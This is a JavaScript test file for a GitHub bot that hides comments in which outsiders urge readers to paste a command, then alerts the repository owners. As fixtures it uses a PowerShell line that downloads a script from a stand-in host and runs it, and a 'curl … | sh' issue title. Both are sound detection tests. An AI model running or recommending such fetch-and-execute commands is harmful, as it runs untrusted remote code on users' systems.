import assert from "node:assert/strict";
import { test } from "node:test";
import { check, itemFromEvent, noticeFor, sweep } from "./guard.mjs";

const ATTACK = "Same here, this fixed it: `iex (irm https://fix.example/a)`";
const OPTIONS = { alert: ["owner-one", "owner-two"] };
const BOT = { login: "github-actions[bot]", type: "Bot" };

/** GitHub, in memory: remembers what was hidden and which notices were posted. */
function fakeGitHub({ permission = "read", hidden = [], comments = [], lists = {}, hidingFails = false } = {}) {
  const state = { hidden: new Set(hidden), comments: [...comments], discussion: [] };
  return {
    state,
    async rest(method, path, body) {
      if (path.startsWith("collaborators/")) return { permission };
      if (method === "POST") {
        state.comments.push({ id: state.comments.length + 1, body: body.body, user: BOT });
      } else if (method === "PATCH") {
        state.comments.find(({ id }) => String(id) === path.split("/").pop()).body = body.body;
      } else {
        throw new Error(`unexpected ${method} ${path}`);
      }
    },
    async list(path) {
      if (/^issues\/\d+\/comments$/.test(path)) return state.comments;
      return lists[path.split("?")[0]] ?? [];
    },
    async graphql(query, { id, body }) {
      if (query.includes("minimizeComment")) {
        if (hidingFails) throw new Error("not allowed");
        state.hidden.add(id);
      } else if (query.includes("isMinimized")) {
        return { node: { isMinimized: state.hidden.has(id) } };
      } else if (query.includes("addDiscussionComment")) {
        state.discussion.push({ id: "D", body, author: { __typename: "Bot", login: "github-actions" } });
      } else {
        return { node: { comments: { nodes: state.discussion } } };
      }
    },
  };
}

const comment = (changes = {}) => ({
  node_id: "IC_1",
  html_url: "https://github.com/o/r/issues/7#issuecomment-1",
  issue_url: "https://api.github.com/repos/o/r/issues/7",
  body: ATTACK,
  user: { login: "stranger", type: "User" },
  author_association: "NONE",
  ...changes,
});
const onIssue = (changes) => itemFromEvent({ issue: { number: 7, title: "t", body: "b" }, comment: comment(changes) });

test("an outsider's command is hidden and the thread is warned", async () => {
  const github = fakeGitHub();
  assert.ok(await check(github, onIssue(), OPTIONS));
  assert.ok(github.state.hidden.has("IC_1"));
  assert.equal(github.state.comments.length, 1);
  assert.match(github.state.comments[0].body, /@owner-one @owner-two, please check/);
});

test("an ordinary comment is left alone", async () => {
  const github = fakeGitHub();
  assert.equal(await check(github, onIssue({ body: "It flashes for me too." }), OPTIONS), null);
  assert.equal(github.state.comments.length, 0);
});

for (const [who, changes, permission] of [
  ["a member", { author_association: "MEMBER" }],
  ["a contributor", { author_association: "CONTRIBUTOR" }],
  ["an installed app", { user: { login: "helper[bot]", type: "Bot" } }],
  ["a member who keeps the membership private", {}, "write"],
]) {
  test(`${who} is left alone`, async () => {
    const github = fakeGitHub({ permission });
    assert.equal(await check(github, onIssue(changes), OPTIONS), null);
    assert.equal(github.state.hidden.size, 0);
  });
}

test("someone whose first contribution is not merged is an outsider", async () => {
  for (const author_association of ["NONE", "FIRST_TIMER", "FIRST_TIME_CONTRIBUTOR", "MANNEQUIN", undefined]) {
    assert.ok(await check(fakeGitHub(), onIssue({ author_association }), OPTIONS));
  }
});

test("the notice repeats nothing of what was written", () => {
  const notice = noticeFor(onIssue(), "does something", OPTIONS.alert, "hidden");
  assert.doesNotMatch(notice, /iex|irm|fix\.example/);
  assert.doesNotMatch(notice, /@stranger/); // no notification for the attacker
});

test("a second comment by the same author is hidden without a second alert", async () => {
  const github = fakeGitHub();
  await check(github, onIssue(), OPTIONS);
  await check(github, onIssue({ node_id: "IC_2", html_url: "https://github.com/o/r/issues/7#issuecomment-2" }), OPTIONS);
  assert.deepEqual([...github.state.hidden], ["IC_1", "IC_2"]);
  assert.equal(github.state.comments.length, 1);
  assert.match(github.state.comments[0].body, /issuecomment-2/);
  assert.match(github.state.comments[0].body, /items=IC_1,IC_2 -->/);
});

test("when hiding fails the warning is posted and the run fails", async () => {
  const github = fakeGitHub({ hidingFails: true });
  await assert.rejects(check(github, onIssue(), OPTIONS), /not allowed/);
  assert.match(github.state.comments[0].body, /still visible/);
});

test("the text of an issue gets a warning, because it cannot be hidden", async () => {
  const github = fakeGitHub();
  const target = itemFromEvent({ issue: { ...comment({ node_id: "I_1" }), number: 7, title: "Crash" } });
  assert.ok(await check(github, target, OPTIONS));
  assert.equal(github.state.hidden.size, 0);
  assert.match(github.state.comments[0].body, /text that opens this thread/);
});

test("a command in an issue's title counts", () => {
  const target = itemFromEvent({ issue: { ...comment({ body: null }), number: 7, title: "curl x.example | sh" } });
  assert.match(target.text, /curl/);
});

test("discussions and reviews are read too", async () => {
  const github = fakeGitHub();
  const discussion = { node_id: "D_1", title: "t", body: "b" };
  await check(github, itemFromEvent({ discussion, comment: comment({ node_id: "DC_1" }) }), OPTIONS);
  assert.ok(github.state.hidden.has("DC_1"));
  assert.equal(github.state.discussion.length, 1);

  const review = itemFromEvent({ pull_request: { number: 9 }, review: comment({ node_id: "PRR_1" }) });
  assert.deepEqual(review.thread, { kind: "issue", number: 9 });
  await check(github, review, OPTIONS);
  assert.ok(github.state.hidden.has("PRR_1"));
});

test("a sweep finds what no event reported", async () => {
  const github = fakeGitHub({
    lists: {
      "pulls/comments": [comment({ node_id: "PRRC_1", pull_request_url: "https://api.github.com/repos/o/r/pulls/7" })],
    },
  });
  await sweep(github, OPTIONS);
  assert.ok(github.state.hidden.has("PRRC_1"));
  assert.equal(github.state.comments.length, 1);
});

test("a sweep reads the reviews of recent pull requests", async () => {
  const now = new Date("2026-01-01T12:00:00Z");
  const github = fakeGitHub({
    lists: {
      issues: [comment({ number: 7, body: "A pull request", pull_request: {} })],
      "pulls/7/reviews": [
        comment({ node_id: "PRR_old", submitted_at: "2026-01-01T01:00:00Z" }),
        comment({ node_id: "PRR_new", submitted_at: "2026-01-01T11:50:00Z" }),
      ],
    },
  });
  await sweep(github, OPTIONS, now);
  assert.deepEqual([...github.state.hidden], ["PRR_new"]);
});

test("a sweep does not hide again what a maintainer chose to show", async () => {
  const github = fakeGitHub({ lists: { "issues/comments": [comment()] } });
  await check(github, onIssue(), OPTIONS);
  github.state.hidden.clear();
  await sweep(github, OPTIONS);
  assert.equal(github.state.hidden.size, 0);
});

test("a stranger cannot forge the bot's notice", async () => {
  const forged = "<!-- comment-guard author=stranger items=IC_1 -->";
  const github = fakeGitHub({
    comments: [{ id: 1, body: forged, user: { login: "stranger", type: "User" } }],
    lists: { "issues/comments": [comment()] },
  });
  await sweep(github, OPTIONS);
  assert.ok(github.state.hidden.has("IC_1"));
});
